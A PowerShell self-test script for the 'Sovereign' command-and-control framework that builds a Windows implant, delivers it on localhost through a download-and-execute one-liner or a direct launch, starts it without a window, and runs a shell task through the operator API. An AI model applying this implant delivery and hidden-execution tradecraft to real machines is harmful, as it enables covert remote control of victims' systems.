# Sovereign: bring a Go agent online on THIS machine through PowerShell.
#
# The PowerShell *delivery* path: PowerShell downloads the real Go EXE and
# starts it. The generated beacon.ps1 template is NOT usable against current
# servers (it only emits plaintext frames, which decodeBeaconEnvelope rejects
# unconditionally) - see ../SKILL.md.
#
#   powershell -NoProfile -ExecutionPolicy Bypass -File ps-local-online.ps1 -DryRun
#   powershell -NoProfile -ExecutionPolicy Bypass -File ps-local-online.ps1 `
#       -User admin -Password '<pw>' -Port 8000 -BeaconPort 8443
#
# Requires: curl.exe (Windows 10+), and a running Sovereign server. No
# PostgreSQL client needed: everything goes through the operator REST API.
[CmdletBinding()]
param(
    [string]$BaseUrl = 'http://127.0.0.1:8000',
    [string]$User = 'admin',
    [string]$Password,
    [int]$BeaconPort = 8443,
    [int]$Interval = 5,
    [int]$Jitter = 0,
    [string]$WorkDir = (Join-Path ([System.IO.Path]::GetTempPath()) 'sovereign-ps-local'),
    [int]$BuildTimeoutSec = 900,
    [int]$OnlineTimeoutSec = 120,
    [int]$TaskTimeoutSec = 90,
    # Print the plan, probe /health, create nothing.
    [switch]$DryRun,
    # Come online through the hosted one-liner (POST /generate/one-liner,
    # payload_type=exe, then run its "PowerShell Download + Exec" command) instead
    # of downloading the artifact through the authenticated operator API. This is
    # the paste-able single PowerShell command; the launch stays windowless.
    [switch]$OneLiner,
    # Deliver and download the artifact but never start the agent process:
    # no console window, no outbound beacon from this host.
    [switch]$NoLaunch,
    # Leave the listener and work dir in place for inspection.
    [switch]$Keep,
    # Force a NEW listener row. The default reuses the existing
    # ps-local-<port> listener so repeated runs do not accumulate rows.
    [switch]$NewListener
)

$ErrorActionPreference = 'Stop'
$ProgressPreference = 'SilentlyContinue'

# Windows PowerShell 5.1 prints in the ANSI code page (936/GB2312 on a zh-CN
# host) while callers decode UTF-8: hostnames like 张剑飞 came out as mojibake.
# Pinning the console encoding keeps every line readable in a UTF-8 terminal,
# a CI log and an agent transcript alike.
try {
    [Console]::OutputEncoding = [System.Text.Encoding]::UTF8
    $OutputEncoding = [System.Text.Encoding]::UTF8
} catch { }

$Curl = 'curl.exe'
if (-not (Get-Command $Curl -ErrorAction SilentlyContinue)) { throw "$Curl not found in PATH" }

function Step([string]$m) { Write-Host "=== $m ===" }
function Ok([string]$m) { Write-Host "  OK   $m" -ForegroundColor Green }
function Info([string]$m) { Write-Host "  ..   $m" -ForegroundColor DarkGray }
function Fail([string]$m) { Write-Host "  FAIL $m" -ForegroundColor Red; throw $m }

$jar = Join-Path $WorkDir 'cookies.txt'
$reqFile = Join-Path $WorkDir 'request.json'
$script:csrf = $null
$listenerId = $null
$listenerReused = $false
$agent = $null
$agentId = $null
$green = $false

function Read-Json([string]$path) {
    if (-not (Test-Path $path)) { return $null }
    $raw = [System.IO.File]::ReadAllText($path, [System.Text.Encoding]::UTF8)
    if (-not $raw.Trim()) { return $null }
    try { return ($raw | ConvertFrom-Json) } catch { return $null }
}

function CurlJson([string]$method, [string]$url, [string]$body = $null, [string]$outFile = $null) {
    if (-not $outFile) { $outFile = Join-Path $WorkDir ("resp-" + [guid]::NewGuid().ToString('n') + '.json') }
    $args = @('-s', '-b', $jar, '-c', $jar, '-H', 'Accept: application/json', '-o', $outFile, '-w', '%{http_code}', '-X', $method)
    if ($script:csrf) { $args += @('-H', "X-CSRF-Token: $script:csrf") }
    if ($null -ne $body) {
        [System.IO.File]::WriteAllText($reqFile, $body, (New-Object System.Text.UTF8Encoding($false)))
        $args += @('-H', 'Content-Type: application/json', '--data-binary', "@$reqFile")
    }
    $code = & $Curl @args $url
    if ($LASTEXITCODE -ne 0) { Fail "$method $url failed (curl exit $LASTEXITCODE)" }
    [pscustomobject]@{ Code = [int]$code; Body = (Read-Json $outFile); Path = $outFile }
}

function Read-Csrf {
    if (-not (Test-Path $jar)) { return $null }
    foreach ($line in [System.IO.File]::ReadAllLines($jar)) {
        if ($line -notmatch 'sovereign_csrf') { continue }
        # curl's jar may prefix HttpOnly domains with "#HttpOnly_"; the
        # name/value columns are unaffected.
        $f = $line -split "`t"
        if ($f.Count -ge 7 -and $f[5] -eq 'sovereign_csrf') { return $f[6] }
    }
    return $null
}

function Get-Health {
    $p = Join-Path $WorkDir 'health.json'
    $code = & $Curl -s -o $p -w '%{http_code}' "$BaseUrl/health"
    if ($LASTEXITCODE -ne 0) { return $null }
    if ($code -ne '200') { return $null }
    return (Read-Json $p)
}

function Invoke-TaskRoundTrip {
    # One shell round-trip proves dispatch, execution gating and result storage.
    # A host the agent classifies as a sandbox refuses shell by design, and that
    # refusal is the correct end-to-end outcome there.
    $body = (@{ agent_id = $agentId; type = 'shell'; command = 'echo SOVEREIGN-PS-LOCAL-OK' } | ConvertTo-Json -Compress)
    $task = CurlJson 'POST' "$BaseUrl/api/v1/tasks" $body (Join-Path $WorkDir 'task-create.json')
    $taskId = $task.Body.data.id
    if (-not $taskId) { Fail "task was not created: $(Get-Content $task.Path -Raw)" }
    $deadline = (Get-Date).AddSeconds($TaskTimeoutSec)
    $t = $null
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 1
        $t = (CurlJson 'GET' "$BaseUrl/api/v1/tasks/$taskId" $null (Join-Path $WorkDir 'task.json')).Body.data
        if ($t.status -eq 'completed' -or $t.status -eq 'failed') { break }
    }
    $result = [string]$t.result
    if ($t.status -eq 'completed' -and $result -match 'SOVEREIGN-PS-LOCAL-OK') {
        Ok "shell round-trip: $($result.Trim())"
    } elseif ([string]$t.error -match 'blocked by ops profile') {
        Ok "shell refused by ops profile (host classified sandbox): $($t.error)"
    } else {
        Fail "task $taskId status=$($t.status) error=$($t.error) result=$result"
    }
}

try {
    if (Test-Path $WorkDir) {
        # A previous -Keep run leaves this directory behind, and a still-running
        # agent holds files inside it. Reuse-then-fail is worse than a fresh dir.
        try {
            Remove-Item -Recurse -Force $WorkDir -ErrorAction Stop
        } catch {
            $WorkDir = "$WorkDir-" + (Get-Date -Format 'HHmmss')
            Write-Host "  previous work dir busy; using $WorkDir"
            $jar = Join-Path $WorkDir 'cookies.txt'
            $reqFile = Join-Path $WorkDir 'request.json'
        }
    }
    New-Item -ItemType Directory -Force -Path $WorkDir | Out-Null

    Step "0/7 probe $BaseUrl"
    $health = Get-Health
    if (-not $health) {
        Fail "no healthy server at $BaseUrl (start it with scripts\deploy.ps1, or pass -BaseUrl). GET /health must answer 200."
    }
    Ok "server $($health.status) version=$($health.version) uptime=$($health.uptime)"

    if ($DryRun) {
        Info "dry run: would log in as $User, create http://127.0.0.1:$BeaconPort, build a windows/exe agent with interval=$Interval jitter=$Jitter,"
        Info "run it from $WorkDir, wait for /api/v1/agents to report online, then round-trip one shell task."
        Info "no password needed for -DryRun; nothing was created."
        exit 0
    }

    if (-not $Password) {
        Fail "pass -Password (the console login). The server prints a generated default on first boot; it is in logs\sovereign.log."
    }

    Step '1/7 log in and read the CSRF cookie'
    $loginBody = "username=$([uri]::EscapeDataString($User))&password=$([uri]::EscapeDataString($Password))"
    $loginOut = Join-Path $WorkDir 'login.txt'
    $code = & $Curl -s -c $jar -o $loginOut -w '%{http_code}' -H 'Accept: application/json' -d $loginBody "$BaseUrl/api/login"
    if ($code -ne '302' -and $code -ne '200') {
        $detail = if (Test-Path $loginOut) { (Get-Content $loginOut -Raw).Trim() } else { '' }
        Fail "login failed (HTTP $code) $detail"
    }
    # An authenticated GET rotates the CSRF cookie to the session-derived value.
    $me = CurlJson 'GET' "$BaseUrl/api/me" $null (Join-Path $WorkDir 'me.json')
    if ($me.Code -ne 200) { Fail "GET /api/me returned $($me.Code)" }
    $script:csrf = Read-Csrf
    if (-not $script:csrf) { Fail 'sovereign_csrf cookie not found after login' }
    Ok "logged in as $User, csrf $($script:csrf.Substring(0, [Math]::Min(8, $script:csrf.Length)))..."

    Step "2/7 resolve the loopback listener on 127.0.0.1:$BeaconPort"
    # One listener per agent is the operator-facing model: a fresh listener per
    # run left a trail of ps-local-* rows (8443/8455/8456/8460 all running).
    # Reuse the named one whenever its identity matches; create only when it is
    # absent. -NewListener forces a fresh row for a genuinely separate exercise.
    $listenerName = "ps-local-$BeaconPort"
    $existing = CurlJson 'GET' "$BaseUrl/api/listeners" $null (Join-Path $WorkDir 'listeners.json')
    $reusable = $null
    if (-not $NewListener -and $existing.Code -eq 200) {
        $reusable = @($existing.Body.data.listeners) | Where-Object {
            $_.name -eq $listenerName -and $_.port -eq $BeaconPort -and $_.host -eq '127.0.0.1'
        } | Select-Object -First 1
    }
    if ($reusable) {
        $listenerReused = $true
        $listenerId = $reusable.id
        $listenerStatus = $reusable.status
        if ($listenerStatus -ne 'running') {
            # The row says stopped while the process may still hold the port: try
            # the enable path, then re-read; a still-stopped listener is reported
            # with its real state instead of being silently replaced.
            $null = CurlJson 'POST' "$BaseUrl/api/listeners/$listenerId/enable" $null (Join-Path $WorkDir 'listener-enable.json')
            Start-Sleep -Seconds 1
            $again = CurlJson 'GET' "$BaseUrl/api/listeners/$listenerId" $null (Join-Path $WorkDir 'listener-get.json')
            if ($again.Code -eq 200) { $listenerStatus = $again.Body.data.listener.status }
        }
        if ($listenerStatus -ne 'running') {
            Fail "listener $listenerId ($listenerName) is $listenerStatus and cannot be enabled; pass -NewListener or another -BeaconPort"
        }
        Ok "listener id=$listenerId status=$listenerStatus (reused $listenerName)"
    } else {
        $listenerJson = (@{
                name    = $listenerName
                scheme  = 'http'
                host    = '127.0.0.1'
                port    = $BeaconPort
                enabled = $true
            } | ConvertTo-Json -Compress)
        $created = CurlJson 'POST' "$BaseUrl/api/listeners" $listenerJson (Join-Path $WorkDir 'listener.json')
        if ($created.Code -ne 200 -and $created.Code -ne 201) {
            Fail "listener creation returned HTTP $($created.Code): $(Get-Content $created.Path -Raw)"
        }
        # Envelope: {"success":true,"data":{"listener":{...}}}
        $listenerId = $created.Body.data.listener.id
        $listenerStatus = $created.Body.data.listener.status
        if (-not $listenerId) { Fail "no listener id in the response: $(Get-Content $created.Path -Raw)" }
        if ($listenerStatus -ne 'running') { Fail "listener $listenerId did not start (status=$listenerStatus)" }
        Ok "listener id=$listenerId status=$listenerStatus (created $listenerName)"
    }

    if ($OneLiner) {
        # ── One-line mode ────────────────────────────────────────────────────
        # POST /generate/one-liner hosts the EXE under /payloads/<id>/ and answers
        # every delivery variant. The "PowerShell Download + Exec" entry is the
        # paste-able single command, so that is literally what runs here: no
        # authenticated artifact download, just the one line an operator would
        # paste into a PowerShell prompt.
        Step '3/5 request the hosted one-liner (payload_type=exe)'
        $form = "listener_id=$listenerId&payload_type=exe&interval=$Interval&jitter=$Jitter"
        $olFile = Join-Path $WorkDir 'oneliner.json'
        $code = & $Curl -s -b $jar -c $jar -H 'Accept: application/json' -H "X-CSRF-Token: $script:csrf" `
            -X POST -d $form -o $olFile -w '%{http_code}' "$BaseUrl/generate/one-liner"
        if ($code -ne '200') { Fail "one-liner generation returned HTTP $code : $(Get-Content $olFile -Raw)" }
        $ol = Read-Json $olFile
        $types = @($ol.data.types)
        if ($types.Count -eq 0) { Fail "no one-liner variants: $(Get-Content $olFile -Raw)" }
        # Keep every variant for reference, then pick the plainest PowerShell one.
        $matrixFile = Join-Path $WorkDir 'oneliner-variants.txt'
        ($types | ForEach-Object { "# $($_.name) - $($_.desc)`n$($_.command)`n" }) |
            Set-Content -Path $matrixFile -Encoding UTF8
        $entry = $types | Where-Object { $_.name -eq 'PowerShell Download + Exec' } | Select-Object -First 1
        if (-not $entry) {
            # Fall back to the verified cradle: it retries and checks SHA-256.
            $entry = $types | Where-Object { $_.name -eq 'PowerShell Download + Verify (SHA256 + retry)' } | Select-Object -First 1
        }
        if (-not $entry) { Fail "no PowerShell variant in the response (see $matrixFile)" }
        $cmd = [string]$entry.command
        Ok "download_url $($ol.data.download_url) sha256 $($ol.data.sha256)"
        Write-Host "  one-liner ($($entry.name)):" -ForegroundColor DarkGray
        Write-Host "    $cmd" -ForegroundColor DarkGray
        Info "all variants: $matrixFile"

        Step '4/5 run that one line (windowless)'
        # The generated command is a command LINE meant to be pasted into a
        # shell prompt, not a script file: storing it as .ps1 makes the OUTER
        # PowerShell expand $p / $env:TEMP while parsing the quoted string and
        # the inner command arrives mangled. A .cmd file hands the line to
        # cmd.exe verbatim, which is exactly the paste-an-operator-does path.
        # ASCII, no BOM: a BOM would glue itself to the first token.
        $oneLineScript = Join-Path $WorkDir 'deliver.cmd'
        [System.IO.File]::WriteAllText($oneLineScript, "@echo off`r`n$cmd`r`n",
            (New-Object System.Text.ASCIIEncoding))
        # The hosted EXE lands at %TEMP%\svc.exe per the generated command, and
        # that path is shared by EVERY run of this skill. Record the PIDs that
        # already exist there so cleanup can never stop another run's agent -
        # killing by path alone did exactly that (a keep-alive agent from an
        # earlier run was stopped and its row deleted).
        $delivered = Join-Path $env:TEMP 'svc.exe'
        $existingPids = @(Get-Process -ErrorAction SilentlyContinue | Where-Object {
                $path = $null
                try { $path = $_.Path } catch { }
                $path -and ($path -eq $delivered)
            } | Select-Object -ExpandProperty Id)
        $psi = New-Object System.Diagnostics.ProcessStartInfo
        $psi.FileName = $env:ComSpec
        $psi.Arguments = "/c `"`"$oneLineScript`"`""
        $psi.UseShellExecute = $false
        $psi.CreateNoWindow = $true
        $psi.WorkingDirectory = $WorkDir
        $runner = [System.Diagnostics.Process]::Start($psi)
        $runner.WaitForExit(90000) | Out-Null
        Ok "delivery command finished (exit $($runner.ExitCode))"
        if (-not (Test-Path $delivered)) { Fail "the one-liner did not produce $delivered" }
        # The delivery line can start one process; WaitForExit only waits for the
        # launcher, so give the detached agent a moment to appear and record the
        # difference (never the whole matching set).
        $newPids = @()
        for ($i = 0; $i -lt 10 -and $newPids.Count -eq 0; $i++) {
            Start-Sleep -Milliseconds 500
            $newPids = @(Get-Process -ErrorAction SilentlyContinue | Where-Object {
                    $path = $null
                    try { $path = $_.Path } catch { }
                    $path -and ($path -eq $delivered) -and ($existingPids -notcontains $_.Id)
                } | Select-Object -ExpandProperty Id)
        }
        $script:runPids = $newPids
        $script:deliveredExe = $delivered
        if ($newPids.Count -gt 0) { Info "this run's agent pid(s): $($newPids -join ', ')" }

        Step '5/5 wait for it to report online'
        $deadline = (Get-Date).AddSeconds($OnlineTimeoutSec)
        $row = $null
        while ((Get-Date) -lt $deadline) {
            if ($script:runPids.Count -gt 0 -and
                -not (Get-Process -Id $script:runPids -ErrorAction SilentlyContinue)) {
                # The run's own process died before registering: stop waiting.
                Info 'the delivered agent process is gone; still checking for its row'
            }
            Start-Sleep -Seconds 2
            $r = CurlJson 'GET' "$BaseUrl/api/v1/agents" $null (Join-Path $WorkDir 'agents.json')
            if ($r.Code -ne 200) { continue }
            $rows = @($r.Body.data.agents)
            $row = $rows | Where-Object { $_.status -eq 'online' } | Select-Object -First 1
            if ($row -and $row.hostname) { break }
        }
        if (-not $row) { Fail "the one-liner agent never appeared online (see $matrixFile and logs\sovereign.log)" }
        $agentId = $row.id
        Ok "agent $agentId online host=$($row.hostname) os=$($row.os)/$($row.arch)"

        Step '5/5 round-trip one task'
        Invoke-TaskRoundTrip
        $green = $true
        Write-Host ''
        Write-Host 'LOCAL POWERSHELL ONE-LINER ONLINE: ALL GREEN' -ForegroundColor Green
        Info "work dir: $WorkDir (agent $agentId, listener $listenerId)"
        return
    }

    Step '3/7 ask for a real windows/exe agent'
    $agentName = 'sovereign-local-agent.exe'
    $form = "listener_id=$listenerId&interval=$Interval&jitter=$Jitter&filename=$agentName"
    # /generate/exe binds form fields, so send a form body instead of JSON.
    $genFile = Join-Path $WorkDir 'generate.json'
    $code = & $Curl -s -b $jar -c $jar -H 'Accept: application/json' -H "X-CSRF-Token: $script:csrf" `
        -X POST -d $form -o $genFile -w '%{http_code}' "$BaseUrl/generate/exe"
    if ($code -ne '200' -and $code -ne '202') { Fail "generate returned HTTP $code : $(Get-Content $genFile -Raw)" }
    $genBody = Read-Json $genFile
    $buildId = $genBody.data.build_id
    if (-not $buildId) { Fail "no build_id: $(Get-Content $genFile -Raw)" }
    Ok "build $buildId queued"

    $deadline = (Get-Date).AddSeconds($BuildTimeoutSec)
    $status = 'building'
    $err = ''
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Seconds 2
        $b = CurlJson 'GET' "$BaseUrl/generate/builds/$buildId" $null (Join-Path $WorkDir 'build.json')
        $status = $b.Body.data.status
        if ($status -ne 'building') { $err = [string]$b.Body.data.error; break }
    }
    if ($status -ne 'completed') { Fail "agent build did not complete: status=$status error=$err" }
    Ok "build completed"

    Step '4/7 download the artifact'
    $agentPath = Join-Path $WorkDir $agentName
    # The SPA middleware answers any non-API GET without Accept: application/json
    # with index.html, so this header is what makes the response the binary.
    $code = & $Curl -s -b $jar -H 'Accept: application/json' -o $agentPath -w '%{http_code}' `
        "$BaseUrl/generate/builds/$buildId/download"
    if ($code -ne '200') { Fail "download returned HTTP $code" }
    if (-not (Test-Path $agentPath)) { Fail 'download produced no file' }
    $size = (Get-Item $agentPath).Length
    if ($size -lt 1024) { Fail "artifact is only $size bytes" }
    $magic = [System.IO.File]::ReadAllBytes($agentPath)[0..1]
    if ($magic[0] -ne 0x4D -or $magic[1] -ne 0x5A) {
        Fail "artifact is not a PE ($size bytes, magic $([System.BitConverter]::ToString($magic))) - SPA shell instead of the binary?"
    }
    Ok "$agentName ($size bytes, MZ)"

    if ($NoLaunch) {
        # Verification mode: the artifact is proven by its magic and hosted TTL,
        # and nothing is executed - no console window, no beacon, no popup.
        Step '5/7 skip launch (-NoLaunch)'
        Ok "artifact ready at $agentPath; agent not started on request"
        $green = $true
        Write-Host ''
        Write-Host 'LOCAL POWERSHELL DELIVERY: ALL GREEN (no agent launched)' -ForegroundColor Green
        Info "listener $listenerId left running; artifact $agentName kept in $WorkDir"
        return
    }

    Step '5/7 start it on this machine'
    # CreateNoWindow + UseShellExecute=false maps to CREATE_NO_WINDOW: the agent
    # is a console binary, and without the flag Windows allocates it a visible
    # console window every time it runs.
    $psi = New-Object System.Diagnostics.ProcessStartInfo
    $psi.FileName = $agentPath
    $psi.WorkingDirectory = $WorkDir
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
    # Keep the agent's identity/scratch files out of the operator's own profile.
    foreach ($pair in @(
            @('TEMP', (Join-Path $WorkDir 'tmp')),
            @('TMP', (Join-Path $WorkDir 'tmp')),
            @('LOCALAPPDATA', (Join-Path $WorkDir 'state/appdata')),
            @('HOME', (Join-Path $WorkDir 'state/home')))) {
        New-Item -ItemType Directory -Force -Path $pair[1] | Out-Null
        $psi.EnvironmentVariables[$pair[0]] = $pair[1]
    }
    $agent = [System.Diagnostics.Process]::Start($psi)
    Ok "agent process $($agent.Id) started"

    Step '6/7 wait for it to report online'
    $deadline = (Get-Date).AddSeconds($OnlineTimeoutSec)
    $row = $null
    while ((Get-Date) -lt $deadline) {
        if ($agent.HasExited) { Fail "the agent exited early with code $($agent.ExitCode)" }
        Start-Sleep -Seconds 2
        $r = CurlJson 'GET' "$BaseUrl/api/v1/agents" $null (Join-Path $WorkDir 'agents.json')
        if ($r.Code -ne 200) { continue }
        # {"success":true,"data":{"agents":[...]}} - the array is at .data.agents.
        $rows = @($r.Body.data.agents)
        $row = $rows | Where-Object { $_.status -eq 'online' } | Select-Object -First 1
        # v3 registration carries no host info; identity arrives on the next
        # encrypted beacon, so waiting for hostname covers the refresh path.
        if ($row -and $row.hostname) { break }
    }
    if (-not $row) { Fail "the agent never appeared as online (check logs\sovereign.log for the beacon rejection reason)" }
    $agentId = $row.id
    Ok "agent $agentId online host=$($row.hostname) os=$($row.os)/$($row.arch) tls_profile=$($row.tls_profile)"

    Step '7/7 round-trip one task'
    Invoke-TaskRoundTrip

    $green = $true
    Write-Host ''
    Write-Host 'LOCAL POWERSHELL ONLINE: ALL GREEN' -ForegroundColor Green
    Info "work dir: $WorkDir (agent $agentId, listener $listenerId)"
}
finally {
    if (-not $Keep) {
        if ($agent -and -not $agent.HasExited) {
            $agent.Kill()
            Write-Host '  agent stopped'
        }
        # One-liner mode never holds a process handle (the delivery script starts
        # the payload detached), so stop exactly the PIDs this run added. The
        # delivered file is NOT deleted: it is shared (%TEMP%\svc.exe) and an
        # earlier keep-alive agent may still be running from it.
        # -Debug/-DryRun paths never populate the list, and @($null) is a
        # one-element array whose element fails Get-Process parameter binding.
        foreach ($procId in @($script:runPids | Where-Object { $_ })) {
            $p = Get-Process -Id $procId -ErrorAction SilentlyContinue
            if ($p) { $p.Kill(); Write-Host "  this run's agent pid $procId stopped" }
        }
    } elseif ($green) {
        Write-Host "  kept: agent left running, listener $listenerId kept, work dir $WorkDir"
    }
    if ($green -and -not $Keep) {
        # Order matters: handleDeleteListener refuses while any implant still
        # names the listener (400 carries agent_count), so the agent row goes
        # first. Both answers are printed - a silent failure here leaves a
        # loopback listener plus an online agent row on the operator's box.
        if ($agentId) {
            $p = Join-Path $WorkDir 'cleanup-agent.json'
            $code = & $Curl -s -b $jar -H 'Accept: application/json' -H "X-CSRF-Token: $script:csrf" `
                -X DELETE -o $p -w '%{http_code}' "$BaseUrl/api/v1/agents/$agentId"
            Write-Host "  agent $agentId deleted (HTTP $code)"
            if ($code -ne '200') { Write-Host "    $(Get-Content $p -Raw -ErrorAction SilentlyContinue)" -ForegroundColor Yellow }
        }
        # The listener is deliberately NOT deleted when this run reused it: it is
        # the standing listener every subsequent run dials, and deleting it would
        # just make the next run create it again. Only a listener this run CREATED
        # is removed.
        if ($listenerId -and -not $listenerReused) {
            $p = Join-Path $WorkDir 'cleanup-listener.json'
            $code = & $Curl -s -b $jar -H 'Accept: application/json' -H "X-CSRF-Token: $script:csrf" `
                -X DELETE -o $p -w '%{http_code}' "$BaseUrl/api/listeners/$listenerId"
            Write-Host "  listener $listenerId deleted (HTTP $code)"
            if ($code -ne '200') { Write-Host "    $(Get-Content $p -Raw -ErrorAction SilentlyContinue)" -ForegroundColor Yellow }
        } elseif ($listenerId) {
            Write-Host "  listener $listenerId kept (reused standing listener)"
        }
        Remove-Item -Recurse -Force $WorkDir -ErrorAction SilentlyContinue
        Write-Host '  cleaned run artifacts'
    } elseif (-not $green -and (Test-Path $WorkDir)) {
        # A red run keeps the cookie jar, artifacts and responses for diagnosis.
        Write-Host "  artifacts kept in $WorkDir"
        $log = Join-Path $PSScriptRoot '..\..\..\logs\sovereign.log'
        if (Test-Path $log) {
            Write-Host '  last beacon-related server log lines:'
            Get-Content $log -Tail 400 | Select-String -Pattern 'Beacon|beacon' | Select-Object -Last 10 | ForEach-Object { Write-Host "    $_" }
        }
    }
}

if (-not $green) { exit 1 }
exit 0
